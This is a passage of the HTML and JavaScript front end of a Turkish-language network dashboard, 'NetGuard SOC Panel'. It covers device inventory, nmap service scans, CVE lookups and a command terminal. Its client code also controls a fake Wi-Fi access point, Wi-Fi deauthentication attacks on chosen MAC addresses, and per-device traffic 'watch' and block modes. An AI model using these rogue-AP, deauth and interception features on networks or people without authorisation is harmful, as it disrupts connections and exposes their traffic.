          <div class="panel-hint">Yeni cihaz katılımları, bağlantı kopmaları ve laboratuvar test işlemleri</div>
        </div>
      </div>
      <div class="feed" id="fullEventFeed" style="max-height:560px"></div>
    </div>
  </section>


  <!-- YENİ SEKME: TÜM CİHAZLAR DENETİMİ & EXCEL AKTARIMI -->
  <section class="section" id="tab-audit">
    <div class="panel">
      <div class="panel-head">
        <div>
          <h2 class="panel-title"><svg class="ico" viewBox="0 0 24 24"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"/><polyline points="14 2 14 8 20 8"/></svg> Oturum Boyunca Giren/Çıkan Tüm Cihazlar & Detaylı Envanter</h2>
          <div class="panel-hint">Sistem açıldığı andan itibaren ağa giren ve çıkan tüm cihazların IP, tür, port, sürüm, izleme/odak, trafik, site ve CVE detaylarını tek tek tarayın ve Excel olarak indirin.</div>
        </div>
        <div class="btn-group">
          <button class="btn btn-watch" id="btnAuditScanAll" onclick="startAuditScanAll()"><svg class="ico ico-sm" viewBox="0 0 24 24"><circle cx="11" cy="11" r="8"/><line x1="21" y1="21" x2="16.65" y2="16.65"/></svg> Tara</button>
          <button class="btn btn-block" id="btnAuditStopAll" onclick="stopAuditScanAll()" style="display:none"><svg class="ico ico-sm" viewBox="0 0 24 24"><rect x="5" y="5" width="14" height="14" rx="2"/></svg> Taramayı Durdur</button>
          <a class="btn btn-norm" id="btnAuditExcel" href="/api/export_session_audit.xlsx"><svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M21 15v4a2 2 0 0 1-2 2H5a2 2 0 0 1-2-2v-4"/><polyline points="7 10 12 15 17 10"/><line x1="12" y1="15" x2="12" y2="3"/></svg> Excel İndir</a>
        </div>
      </div>

      <div class="toolbar" style="margin-bottom:12px">
        <input class="search-input" id="auditSearch" placeholder="IP, MAC, cihaz adı, tür, port, sürüm veya site ara...">
        <button class="filter-btn active" data-afilter="all" onclick="setAuditFilter('all', this)">Tümü</button>
        <button class="filter-btn" data-afilter="online" onclick="setAuditFilter('online', this)">Aktif Ağda</button>
        <button class="filter-btn" data-afilter="left" onclick="setAuditFilter('left', this)">Ayrılanlar</button>
        <button class="filter-btn" data-afilter="rogue" onclick="setAuditFilter('rogue', this)">Sahte Wi-Fi</button>
        <button class="filter-btn" data-afilter="cve" onclick="setAuditFilter('cve', this)">Açık CVE'li</button>
      </div>

      <div id="auditStatusBar" style="margin-bottom:14px;padding:10px 14px;background:#080c17;border:1px solid var(--border);border-radius:10px;font-size:12px;color:var(--muted);display:flex;justify-content:space-between;align-items:center;flex-wrap:wrap;gap:10px">
        <span id="auditStatusText">Hazır · Oturum boyunca görülen tüm cihazlar listeleniyor.</span>
        <span class="mono c-cyan" id="auditProgressText">0 / 0</span>
      </div>

      <div class="table-wrap">
        <table style="min-width:1460px">
          <thead>
            <tr>
              <th>IP Adresi</th>
              <th>Cihaz / Tür / Üretici</th>
              <th>Giriş-Çıkış Durumu</th>
              <th>Portlar & Sürümler</th>
              <th>İzleme / Odak & Trafik</th>
              <th>Siteler, Harici IP & Engeller</th>
              <th>Zaman & CVE</th>
            </tr>
          </thead>
          <tbody id="auditTableBody"></tbody>
        </table>
      </div>
    </div>
  </section>

  <!-- TAB 8: PANEL TERMİNALİ -->
  <section class="section" id="tab-terminal">
    <div class="panel">
      <div class="panel-head">
        <div>
          <h2 class="panel-title"><svg class="ico" viewBox="0 0 24 24"><polyline points="4 17 10 11 4 5"/><line x1="12" y1="19" x2="20" y2="19"/></svg> Panel İçi Tanı & Doğrulama Terminali</h2>
          <div class="panel-hint">Ağ durumu, DNS/CVE kayıtları, Nmap, ping ve ARP komutlarını geçmiş (↑/↓) ve hedef seçici ile çalıştırın</div>
        </div>
        <div class="btn-group">
          <select class="dev-select" id="termTargetSelect" style="min-width:190px;max-width:240px;padding:6px 10px;font-size:11.5px" onchange="applyTermTarget()">
            <option value="">Hedef IP Seç...</option>
          </select>
          <button class="btn btn-ghost" onclick="runPresetTerm('status')">Durum</button>
          <button class="btn btn-ghost" onclick="runPresetTerm('arp -a')">ARP</button>
          <button class="btn btn-ghost" onclick="runPresetTerm('nmap -sV ' + (getTermTargetIp() || '127.0.0.1'))">Nmap -sV</button>
          <button class="btn btn-ghost" onclick="copyTermBox()">Kopyala</button>
          <button class="btn btn-block" id="btnTermCancel" onclick="cancelTermCmd()" style="display:none;padding:6px 10px;font-size:11px">⏹ Durdur</button>
          <button class="btn btn-block" style="padding:6px 10px;font-size:11px" onclick="clearTermBox()">Temizle</button>
        </div>
      </div>

      <div class="toolbar" style="margin-bottom:10px">
        <input class="search-input" id="termFilterInput" style="max-width:280px;padding:7px 12px 7px 34px;font-size:12px" placeholder="Çıktı içinde ara..." oninput="filterTermOutput()">
        <span class="dev-count-hint" id="termHistoryHint">Geçmiş: ↑ / ↓</span>
      </div>

      <div id="termOutput" class="mono" style="background:#050811;border:1px solid var(--border);border-radius:10px;padding:14px;height:390px;overflow-y:auto;white-space:pre-wrap;font-size:12px;line-height:1.55;color:#cbd5e1;margin-bottom:12px">NetGuard SOC Panel Terminali v2 hazır. Komut yazıp Enter'a basın, ↑/↓ ile geçmişte gezin veya üstteki hızlı komutları kullanın. (Yardım: help)</div>

      <form class="toolbar" style="margin-bottom:0" onsubmit="submitTermForm(event)">
        <input class="search-input" id="termInput" placeholder="Komut girin (örn: status, nmap -sV 192.168.1.1, dns, vulns, ping -n 2 8.8.8.8, help)..." autocomplete="off">
        <button class="btn btn-norm" type="submit" id="btnTermRun">▶ Çalıştır</button>
      </form>
    </div>
  </section>
</main>
<div class="toast-stack" id="toastStack"></div>

<script>
const $ = id => document.getElementById(id);

const UI_ICONS = {
  eye: '<svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M1 12s4-8 11-8 11 8 11 8-4 8-11 8-11-8-11-8z"/><circle cx="12" cy="12" r="3"/></svg>',
  gauge: '<svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M12 14l4-4"/><path d="M3.34 19a10 10 0 1 1 17.32 0"/></svg>',
  ban: '<svg class="ico ico-sm" viewBox="0 0 24 24"><circle cx="12" cy="12" r="10"/><line x1="4.93" y1="4.93" x2="19.07" y2="19.07"/></svg>',
  check: '<svg class="ico ico-sm" viewBox="0 0 24 24"><polyline points="20 6 9 17 4 12"/></svg>',
  search: '<svg class="ico ico-sm" viewBox="0 0 24 24"><circle cx="11" cy="11" r="8"/><line x1="21" y1="21" x2="16.65" y2="16.65"/></svg>',
  edit: '<svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M11 4H4a2 2 0 0 0-2 2v14a2 2 0 0 0 2 2h14a2 2 0 0 0 2-2v-7"/><path d="M18.5 2.5a2.121 2.121 0 0 1 3 3L12 15l-4 1 1-4 9.5-9.5z"/></svg>',
  tag: '<svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M20.59 13.41l-7.17 7.17a2 2 0 0 1-2.83 0L2 12V2h10l8.59 8.59a2 2 0 0 1 0 2.82z"/><line x1="7" y1="7" x2="7.01" y2="7"/></svg>',
  zap: '<svg class="ico ico-sm" viewBox="0 0 24 24"><polygon points="13 2 3 14 12 14 11 22 21 10 12 10 13 2"/></svg>',
  target: '<svg class="ico ico-sm" viewBox="0 0 24 24"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg>',
  stop: '<svg class="ico ico-sm" viewBox="0 0 24 24"><rect x="5" y="5" width="14" height="14" rx="2"/></svg>',
  play: '<svg class="ico ico-sm" viewBox="0 0 24 24"><polygon points="5 3 19 12 5 21 5 3"/></svg>',
  pause: '<svg class="ico ico-sm" viewBox="0 0 24 24"><rect x="6" y="4" width="4" height="16"/><rect x="14" y="4" width="4" height="16"/></svg>',
  wifi: '<svg class="ico ico-sm" viewBox="0 0 24 24"><path d="M5 12.55a11 11 0 0 1 14.08 0"/><path d="M8.53 16.11a6 6 0 0 1 6.95 0"/><circle cx="12" cy="20" r="1"/></svg>'
};

function showToast(msg, type = "info") {
  const stack = $("toastStack");
  if (!stack) return;
  const el = document.createElement("div");
  el.className = "toast " + type;
  const icon = type === "ok" ? UI_ICONS.check : type === "err" ? UI_ICONS.ban : UI_ICONS.target;
  el.innerHTML = `<span class="${type === 'ok' ? 'c-green' : type === 'err' ? 'c-red' : 'c-cyan'}">${icon}</span><span>${escHtml(msg)}</span>`;
  stack.appendChild(el);
  setTimeout(() => {
    el.style.opacity = "0";
    el.style.transform = "translateY(8px)";
    el.style.transition = "all .2s ease";
    setTimeout(() => el.remove(), 220);
  }, 3200);
}

const fmtB = n => { const u=["B","KB","MB","GB","TB"]; let i=0; while(n>=1024&&i<4){n/=1024;i++} return n.toFixed(i?1:0)+" "+u[i]; };
const msCls = v => v==null?"c-red":v<50?"c-green":v<150?"c-amber":"c-red";

let appData = null;
let currentFilter = "all";
let focusIp = null;
let dnsPaused = false;
let failCount = 0;

function switchTab(tab) {
  document.querySelectorAll(".nav-item").forEach(n => n.classList.toggle("active", n.dataset.tab === tab));
  document.querySelectorAll(".section").forEach(s => s.classList.remove("active"));
  $("tab-" + tab).classList.add("active");
  const isTopo = tab === "topology";
  document.body.classList.toggle("topo-focus-mode", isTopo);
  window.scrollTo({top: 0, behavior: "instant"});
  if (isTopo && appData) {
    topoState.autoFitted = false;
    requestAnimationFrame(() => drawTopology());
  }
  if (tab === "audit") {
    fetchSessionAudit();
  }
}

document.querySelectorAll(".nav-item").forEach(el => {
  el.onclick = () => switchTab(el.dataset.tab);
});

document.querySelectorAll("#tab-devices .filter-btn[data-filter]").forEach(btn => {
  btn.onclick = () => {
    document.querySelectorAll("#tab-devices .filter-btn[data-filter]").forEach(b => b.classList.remove("active"));
    btn.classList.add("active");
    currentFilter = btn.dataset.filter;
    if (appData) renderDevices();
  };
});

$("focusSelect").onchange = (e) => {
  focusIp = e.target.value || null;
  $("deepScanResult").textContent = "Tarama başlatmak için sağdaki butona tıklayın.";
  if ($("cveSearchBox")) { $("cveSearchBox").style.display = "none"; $("cveSearchBox").innerHTML = ""; }
  renderFocusPanel();
};


const termCmdHistory = [];
let termHistIdx = -1;

function getTermTargetIp() {
  const sel = $("termTargetSelect");
  if (sel && sel.value) return sel.value;
  return focusIp || (appData && appData.gateway) || "";
}

function syncTermTargets() {
  const sel = $("termTargetSelect");
  if (!sel || !appData) return;
  const prev = sel.value || focusIp || "";
  const opts = ['<option value="">Hedef IP Seç...</option>'];
  if (appData.gateway) opts.push(`<option value="${escHtml(appData.gateway)}" ${prev === appData.gateway ? "selected" : ""}>Modem (${escHtml(appData.gateway)})</option>`);
  if (appData.own_ip) opts.push(`<option value="${escHtml(appData.own_ip)}" ${prev === appData.own_ip ? "selected" : ""}>Bu PC (${escHtml(appData.own_ip)})</option>`);
  (appData.devices || []).forEach(d => {
    if (d.ip !== appData.gateway && d.ip !== appData.own_ip) {
      opts.push(`<option value="${escHtml(d.ip)}" ${prev === d.ip ? "selected" : ""}>${escHtml(d.ip)} · ${escHtml(d.display_name)}</option>`);
    }
  });
  sel.innerHTML = opts.join("");
}

function applyTermTarget() {
  const ip = getTermTargetIp();
  const inp = $("termInput");
  if (ip && inp) {
    if (!inp.value.trim()) inp.value = "nmap -sV " + ip;
    else inp.value = inp.value.trim().replace(/(\d+\.\d+\.\d+\.\d+)$/, ip);
    inp.focus();
  }
}

function filterTermOutput() {
  const q = ($("termFilterInput") ? $("termFilterInput").value : "").trim().toLowerCase();
  const out = $("termOutput");
  if (!out) return;
  out.querySelectorAll(".t-entry").forEach(el => {
    const txt = (el.textContent || "").toLowerCase();
    el.style.display = (!q || txt.includes(q)) ? "block" : "none";
  });
}

function copyTermBox() {
  const out = $("termOutput");
  if (!out) return;
  const txt = out.innerText || "";
  if (navigator.clipboard && navigator.clipboard.writeText) {
    navigator.clipboard.writeText(txt).then(() => showToast("Terminal çıktısı kopyalandı", "ok")).catch(() => {});
  }
}

async function cancelTermCmd() {
  try {
    const r = await fetch("/api/term_cancel", {method: "POST"});
    const res = await r.json();
    showToast(res.msg || "Komut durduruldu", res.ok ? "ok" : "info");
  } catch (e) {}
}

function appendTermLine(text, color = "#cbd5e1") {
  const out = $("termOutput");
  if (!out) return;
  const line = document.createElement("div");
  line.className = "t-entry";
  line.style.color = color;
  line.style.marginBottom = "8px";
  line.style.paddingBottom = "6px";
  line.style.borderBottom = "1px solid rgba(148,163,184,0.08)";
  line.textContent = text;
  out.appendChild(line);
  filterTermOutput();
  out.scrollTop = out.scrollHeight;
}

function clearTermBox() {
  const out = $("termOutput");
  if (out) out.innerHTML = "";
}

async function execTermCommand(cmd) {
  const trimmed = (cmd || "").trim();
  if (!trimmed) return;
  if (trimmed.toLowerCase() === "clear") {
    clearTermBox();
    return;
  }
  if (!termCmdHistory.length || termCmdHistory[termCmdHistory.length - 1] !== trimmed) {
    termCmdHistory.push(trimmed);
  }
  termHistIdx = termCmdHistory.length;
  const nowStr = new Date().toLocaleTimeString("tr-TR", {hour12: false});
  appendTermLine(`[${nowStr}] $ ${trimmed}`, "#38bdf8");

  const btn = $("btnTermRun");
  const stopBtn = $("btnTermCancel");
  if (btn) btn.disabled = true;
  if (stopBtn) stopBtn.style.display = "inline-flex";
  try {
    const r = await fetch("/api/term_exec", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({command: trimmed})
    });
    const res = await r.json();
    if (res.output) appendTermLine(res.output, res.ok ? "#e2e8f0" : "#fb7185");
    if (!res.ok && res.msg) appendTermLine(res.msg, "#fb7185");
    else if (res.msg) appendTermLine(`✓ ${res.msg}`, "#34d399");
  } catch (e) {
    appendTermLine("İstek hatası: " + e.message, "#fb7185");
  } finally {
    if (btn) btn.disabled = false;
    if (stopBtn) stopBtn.style.display = "none";
  }
}

function submitTermForm(e) {
  e.preventDefault();
  const inp = $("termInput");
  if (!inp) return;
  const cmd = inp.value;
  inp.value = "";
  execTermCommand(cmd);
}

function runPresetTerm(cmd) {
  switchTab("terminal");
  execTermCommand(cmd);
}

function toggleDnsPause() {
  dnsPaused = !dnsPaused;
  $("pauseDnsBtn").innerHTML = dnsPaused ? `${UI_ICONS.play} Akışı Devam Ettir` : `${UI_ICONS.pause} Akışı Duraklat`;
}

let _scanPollTimer = null;

function _setScanBtnBusy(busy) {
  const btn = $("btnScanNow");
  if (!btn) return;
  btn.disabled = busy;
  btn.innerHTML = busy
    ? `⏳ Taranıyor...`
    : `<svg class="ico ico-sm" viewBox="0 0 24 24"><polyline points="23 4 23 10 17 10"/><path d="M20.49 15a9 9 0 1 1-2.12-9.36L23 10"/></svg> Şimdi Tara`;
}

function _startScanPolling() {
  if (_scanPollTimer) clearInterval(_scanPollTimer);
  let ticks = 0;
  _scanPollTimer = setInterval(async () => {
    ticks++;
    await update();
    const stillScanning = Boolean(appData && appData.scanning);
    _setScanBtnBusy(stillScanning);
    if (!stillScanning || ticks >= 25) {
      clearInterval(_scanPollTimer);
      _scanPollTimer = null;
      _setScanBtnBusy(false);
    }
  }, 800);
}

async function triggerScan() {
  _setScanBtnBusy(true);
  try {
    const r = await fetch("/api/scan_now", {method: "POST"});
    const res = await r.json().catch(() => ({}));
    showToast(res.msg || "Ağ taraması başlatıldı", res.ok !== false ? "info" : "err");
    await update();
    _startScanPolling();
  } catch (e) {
    _setScanBtnBusy(false);
    showToast("Tarama başlatılamadı: " + e.message, "err");
  }
}


async function bulkRogueKick(mode) {
  if (!appData || !appData.fake_wifi) return;
  const rClients = appData.fake_wifi.clients_detail || [];
  if (!rClients.length) {
    showToast("Sahte Wi-Fi ağında bağlı istemci bulunamadı", "info");
    return;
  }
  for (const d of rClients) {
    await setDeviceMode(d.ip, d.mac, mode, false);
  }
  showToast(mode === "block" ? "Sahte Wi-Fi cihazları ağdan atılıyor" : "Sahte Wi-Fi cihazları normale döndürülüyor", "ok");
  update();
}

async function controlFakeWifi(action) {
  const ssid = $("apSsidInput").value.trim();
  const password = $("apPassInput").value.trim();
  $("apMsg").textContent = "İşlem uygulanıyor, lütfen bekleyin...";
  try {
    const r = await fetch("/api/fake_wifi", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({action, ssid, password})
    });
    const res = await r.json();
    $("apMsg").textContent = res.msg;
    $("apMsg").style.color = res.ok ? "var(--green)" : "var(--red)";
    update();
  } catch (e) {
    $("apMsg").textContent = "İstek hatası: " + e.message;
  }
}

async function runDeepScan() {
  if (!focusIp) return;
  const btn = $("btnDeepScan");
  const box = $("deepScanResult");
  btn.disabled = true;
  btn.textContent = "⏳ Taranıyor (Nmap -sV)...";
  box.textContent = `${focusIp} için port, durum, servis ve versiyon taraması (nmap -sV) yapılıyor...`;
  try {
    const r = await fetch("/api/deep_scan", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({ip: focusIp})
    });
    const res = await r.json();
    if (res.ok && res.data) {
      const d = res.data;
      const ni = d.network_info || {};
      const metaBar = `
        <div style="display:flex;flex-wrap:wrap;gap:10px;align-items:center;padding:10px 12px;margin-bottom:12px;background:#080c17;border:1px solid var(--border);border-radius:10px;font-size:11.5px">
          <span><b style="color:var(--muted)">Ağ / SSID:</b> <span class="c-cyan">${escHtml(ni.ssid || "-")}</span> <span class="mono" style="color:var(--dim)">(${escHtml(ni.subnet || "-")})</span></span>
          <span style="color:var(--border-hi)">|</span>
          <span><b style="color:var(--muted)">Wi-Fi Adaptörü:</b> <span class="mono" style="color:var(--text)">${escHtml(ni.adapter || ni.iface || "-")}</span></span>
          <span style="color:var(--border-hi)">|</span>
          <span><b style="color:var(--muted)">Seri No:</b> <span class="mono c-green">${escHtml(d.serial_number || "-")}</span></span>
          <span style="color:var(--border-hi)">|</span>
          <span><b style="color:var(--muted)">Anakart:</b> <span class="mono c-amber">${escHtml(d.motherboard || "-")}</span>${d.motherboard_info && d.motherboard_info.query ? ` <button class="btn btn-ghost" style="padding:2px 7px;font-size:10.5px;margin-left:4px" onclick="searchCvesInPanel('${escHtml(d.motherboard_info.query.replace(/'/g, "\'"))}','Anakart','Motherboard','${escHtml((d.motherboard || '').replace(/'/g, "\'"))}')">Anakart Sorgula</button>` : ""}</span>
          <span style="color:var(--border-hi)">|</span>
          <span><b style="color:var(--muted)">Motor:</b> <span class="port-badge" style="margin:0">${escHtml(d.engine || "Active Probe")}</span></span>
          <span style="margin-left:auto;color:var(--dim)" class="mono">${d.ping_ms != null ? d.ping_ms + " ms" : "Ping kapalı"}</span>
        </div>`;

      if (!d.ports.length) {
        box.innerHTML = metaBar + `<div style="padding:8px 4px"><span class="c-green">✓ Tarama tamamlandı:</span> Açık port tespit edilmedi (Güvenlik duvarı aktif olabilir).</div>`;
      } else {
        const rowsHtml = d.ports.map(p => {
          const portStr = p.port_str || (p.port + "/tcp");
          const stateStr = p.state || "open";
          const hasVer = p.version && p.version !== "Sürüm tespit edilemedi";
          const rawQuery = hasVer ? p.version.replace(/\(.*?\)|\[.*?\]/g, "").trim() : p.service;
          const safeQ = rawQuery.replace(/'/g, "\'");
          const safeSvc = (p.service || "").replace(/'/g, "\'");
          const safeVer = (p.version || "").replace(/'/g, "\'");
          return `
            <tr>
              <td class="mono"><span class="port-badge">${escHtml(portStr)}</span></td>
              <td><span class="tag tag-on">${escHtml(stateStr)}</span></td>
              <td class="mono" style="font-weight:600;color:var(--text)">${escHtml(p.service)}</td>
              <td>
                <span class="site-root" style="${!hasVer ? 'color:var(--muted);background:rgba(148,163,184,0.08);border-color:rgba(148,163,184,0.18)' : ''}">${escHtml(p.version || "Sürüm tespit edilemedi")}</span>
                ${p.banner && p.banner !== p.version ? `<div class="site-raw" style="margin-top:3px">${escHtml(p.banner)}</div>` : ""}
              </td>
              <td style="text-align:right;white-space:nowrap">
                <div class="btn-group" style="justify-content:flex-end">
                  <button class="btn btn-watch" style="padding:4px 8px;font-size:11px" onclick="searchCvesInPanel('${escHtml(safeQ)}','${escHtml(portStr)}','${escHtml(safeSvc)}','${escHtml(safeVer)}')" title="NVD veritabanında ara ve sonuçları panelde göster">${UI_ICONS.search} CVE Ara</button>
                  <button class="btn btn-amber" style="padding:4px 8px;font-size:11px" onclick="promptAddVuln('${escHtml(portStr)}','${escHtml(safeSvc)}','${escHtml(safeVer)}')">+ Kaydet</button>
                </div>
              </td>
            </tr>`;
        }).join("");

        box.innerHTML = metaBar + `
          <div class="table-wrap">
            <table style="min-width:680px">
              <thead>
                <tr>
                  <th style="width:110px">PORT</th>
                  <th style="width:100px">STATE</th>
                  <th style="width:160px">SERVICE</th>
                  <th>VERSION</th>
                  <th style="width:205px;text-align:right">ANALİZ & TAKİP</th>
                </tr>
              </thead>
              <tbody>${rowsHtml}</tbody>
            </table>
          </div>`;
      }
    }
  } catch (e) {
    box.textContent = "Tarama hatası: " + e.message;
  } finally {
    btn.disabled = false;
    btn.innerHTML = `${UI_ICONS.search} Derin Port & Sürüm Tara`;
  }
}



let _lastCveItems = [];
let _lastCveCtx = {portStr: "", service: "", version: ""};

async function searchCvesInPanel(query, portStr, service, version) {
  const box = $("cveSearchBox");
  if (!box) return;
  _lastCveCtx = {portStr: portStr || "", service: service || "", version: version || ""};
  box.style.display = "block";
  box.innerHTML = `<div style="font-size:12.5px;color:var(--cyan)">⏳ <b>${escHtml(query)}</b> için NIST NVD veritabanında CVE araması yapılıyor...</div>`;
  box.scrollIntoView({behavior: "smooth", block: "nearest"});

  try {
    const r = await fetch("/api/cve_search", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({query})
    });
    const res = await r.json();
    const nvdUrl = "https://nvd.nist.gov/vuln/search/results?form_type=Basic&results_type=overview&query=" + encodeURIComponent(query) + "&search_type=all";

    if (!res.ok) {
      box.innerHTML = `<div style="display:flex;justify-content:space-between;align-items:center;gap:10px;flex-wrap:wrap">
        <span class="c-red" style="font-size:12px">⚠ ${escHtml(res.msg || "Arama başarısız")}</span>
        <a class="btn btn-ghost" style="padding:4px 9px;font-size:11px" href="${nvdUrl}" target="_blank" rel="noopener noreferrer">NVD'de Aç ↗</a>
      </div>`;
      return;
    }

    _lastCveItems = res.items || [];
    const header = `
      <div style="display:flex;justify-content:space-between;align-items:center;gap:10px;flex-wrap:wrap;margin-bottom:10px">
        <div style="font-size:12.5px">
          <b>🔎 NVD CVE Sonuçları:</b> <span class="c-cyan">${escHtml(query)}</span>
          <span style="color:var(--muted);margin-left:6px">(Toplam ${res.total} kayıt, ilk ${_lastCveItems.length} gösteriliyor)</span>
        </div>
        <div class="btn-group">
          <a class="btn btn-ghost" style="padding:4px 9px;font-size:11px" href="${nvdUrl}" target="_blank" rel="noopener noreferrer">Tümünü NVD'de Aç ↗</a>
          <button class="btn btn-ghost" style="padding:4px 8px;font-size:11px" onclick="$('cveSearchBox').style.display='none'">Kapat ✕</button>
        </div>
      </div>`;

    if (!_lastCveItems.length) {
      box.innerHTML = header + `<div style="color:var(--muted);font-size:12px;padding:8px 4px">Bu sorgu için NVD veritabanında eşleşen CVE kaydı bulunamadı.</div>`;
      return;
    }

    const cards = _lastCveItems.map((it, idx) => {
      const sevCls = it.severity === "Kritik" ? "tag-blk" : it.severity === "Yüksek" ? "tag-rogue" : "tag-watch";
      const scoreTxt = it.score != null ? `CVSS ${it.score}` : "CVSS -";
      return `
        <div class="site-card" style="align-items:flex-start;margin-bottom:6px">
          <div style="flex:1;min-width:0">
            <div class="site-left" style="margin-bottom:4px">
              <span class="tag ${sevCls}">${escHtml(it.severity)} · ${escHtml(scoreTxt)}</span>
              <a class="port-badge" style="text-decoration:none" href="${escHtml(it.url)}" target="_blank" rel="noopener noreferrer">${escHtml(it.id)} ↗</a>
              <span class="feed-time">${escHtml(it.published || "")}</span>
            </div>
            <div style="font-size:12px;color:var(--muted);line-height:1.45">${escHtml(it.description)}</div>
          </div>
          <button class="btn btn-amber" style="padding:5px 9px;font-size:11px;flex-shrink:0" onclick="quickSaveVuln(${idx})">+ Cihaza Kaydet</button>
        </div>`;
    }).join("");

    box.innerHTML = header + `<div class="feed" style="max-height:320px">${cards}</div>`;
  } catch (e) {
    box.innerHTML = `<div class="c-red" style="font-size:12px">Bağlantı hatası: ${escHtml(e.message)}</div>`;
  }
}

async function quickSaveVuln(idx) {
  if (!focusIp || !appData) return;
  const it = _lastCveItems[idx];
  if (!it) return;
  const d = appData.devices.find(x => x.ip === focusIp);
  const mac = d ? d.mac : "";
  try {
    const r = await fetch("/api/vulns", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({
        action: "add",
        ip: focusIp,
        mac,
        port: _lastCveCtx.portStr,
        service: _lastCveCtx.service,
        version: _lastCveCtx.version,
        cve: it.id,
        severity: it.severity,
        note: it.description
      })
    });
    const res = await r.json();
    showToast(`${it.id} cihaza kaydedildi`, res.ok ? "ok" : "err");
    update();
  } catch (e) {
    showToast("Kayıt hatası: " + e.message, "err");
  }
}

async function promptAddVuln(portStr, service, version) {
  if (!focusIp || !appData) return;
  const d = appData.devices.find(x => x.ip === focusIp);
  const mac = d ? d.mac : "";
  const cve = prompt("Bulduğunuz CVE kodu veya başlık (örn: CVE-2024-1234):", "");
  if (cve === null || !cve.trim()) return;
  const sevPick = prompt("Risk Seviyesi seçin:\n1. Kritik\n2. Yüksek\n3. Orta\n4. Düşük", "2");
  if (sevPick === null) return;
  const sevMap = {"1": "Kritik", "2": "Yüksek", "3": "Orta", "4": "Düşük"};
  const severity = sevMap[sevPick.trim()] || sevPick.trim() || "Orta";
  const note = prompt("Çözüm / Yama notu (örn: Yazılımı güncelle veya 445 portunu kapat):", "") || "";
  try {
    const r = await fetch("/api/vulns", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({action: "add", ip: focusIp, mac, port: portStr, service, version, cve: cve.trim(), severity, note})
    });
    const res = await r.json();
    showToast(res.msg, res.ok ? "ok" : "err");
    update();
  } catch (e) {
    showToast("Kayıt hatası: " + e.message, "err");
  }
}

async function setVulnStatus(id, status) {
  try {
    const r = await fetch("/api/vulns", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({action: "status", id, status})
    });
    const res = await r.json();
    showToast(res.msg, res.ok ? "ok" : "err");
    update();
  } catch (e) {}
}

async function deleteVuln(id) {
  try {
    const r = await fetch("/api/vulns", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({action: "delete", id})
    });
    const res = await r.json();
    showToast(res.msg, res.ok ? "ok" : "err");
    update();
  } catch (e) {}
}

async function sendDeauth(mac) {
  try {
    const r = await fetch("/api/deauth", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({mac})
    });
    const res = await r.json();
    showToast(res.msg, res.ok ? "ok" : "err");
  } catch (e) {
    showToast("Hata: " + e.message, "err");
  }
}

const COMMON_DEVICE_TYPES = [
  "Modem / Gateway", "Bu Bilgisayar (Admin)", "Windows PC", "Mac / MacBook",
  "iPhone / iPad", "Android Telefon", "Android Tablet", "Akıllı TV",
  "Yazıcı", "IP Kamera", "Oyun Konsolu", "Akıllı Ev Cihazı (IoT)",
  "Router / Access Point", "NAS / Sunucu", "Bilinmiyor"
];

async function editDeviceType(mac, currentType) {
  const list = COMMON_DEVICE_TYPES.map((t, i) => `${i + 1}. ${t}`).join("\n");
  const pick = prompt(
    `Cihaz türünü seçin (numara yazın) veya kendi metninizi girin:\n${list}\n\nMevcut: ${currentType || "-"}`,
    currentType || ""
  );
  if (pick === null) return;
  const trimmed = pick.trim();
  const idx = parseInt(trimmed, 10);
  const finalType = (!isNaN(idx) && idx >= 1 && idx <= COMMON_DEVICE_TYPES.length)
    ? COMMON_DEVICE_TYPES[idx - 1] : trimmed;
  try {
    await fetch("/api/device_type", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({mac, device_type: finalType})
    });
    update();
  } catch (e) {}
}

async function editDeviceAlias(mac, currentAlias) {
  const name = prompt("Bu cihaz için kalıcı bir isim girin (boş bırakırsanız silinir):", currentAlias || "");
  if (name === null) return;
  try {
    await fetch("/api/device_alias", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({mac, alias: name})
    });
    update();
  } catch (e) {}
}

async function sendWol(mac) {
  try {
    const r = await fetch("/api/wol", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({mac})
    });
    const res = await r.json();
    showToast(res.msg, res.ok ? "ok" : "err");
  } catch (e) {}
}

function scanDevicePorts(ip, mac) {
  openDeviceFocus(ip, mac, false);
  runDeepScan();
}

function openDeviceFocus(ip, mac, autoWatch = false) {
  focusIp = ip;
  switchTab("focus");
  if (autoWatch && appData && appData.has_scapy) {
    const d = appData.devices.find(x => x.ip === ip);
    if (d && d.control_mode !== "watch" && ip !== appData.own_ip && ip !== appData.gateway) {
      setDeviceMode(ip, mac, "watch", false);
    }
  }
  renderFocusPanel();
}

async function setDeviceMode(ip, mac, mode, doRefresh = true) {
  try {
    const r = await fetch("/api/device_mode", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({ip, mac, mode})
    });
    const res = await r.json();
    if (!res.ok) showToast("Uyarı: " + res.msg, "err");
    else if (doRefresh) update();
  } catch (e) {
    showToast("İstek hatası: " + e.message, "err");
  }
}

async function quickBlockPreset(dom) {
  if (!focusIp) return;
  await toggleDomainBlock(focusIp, dom, "add");
}

async function addBlockedDomain() {
  if (!focusIp) return;
  const inp = $("blockDomainInput");
  const domain = inp.value.trim();
  if (!domain) return;
  await toggleDomainBlock(focusIp, domain, "add");
  inp.value = "";
}

async function toggleDomainBlock(ip, domain, action) {
  try {
    const r = await fetch("/api/domain_block", {
      method: "POST",
      headers: {"Content-Type": "application/json"},
      body: JSON.stringify({ip, domain, action})
    });
    const res = await r.json();
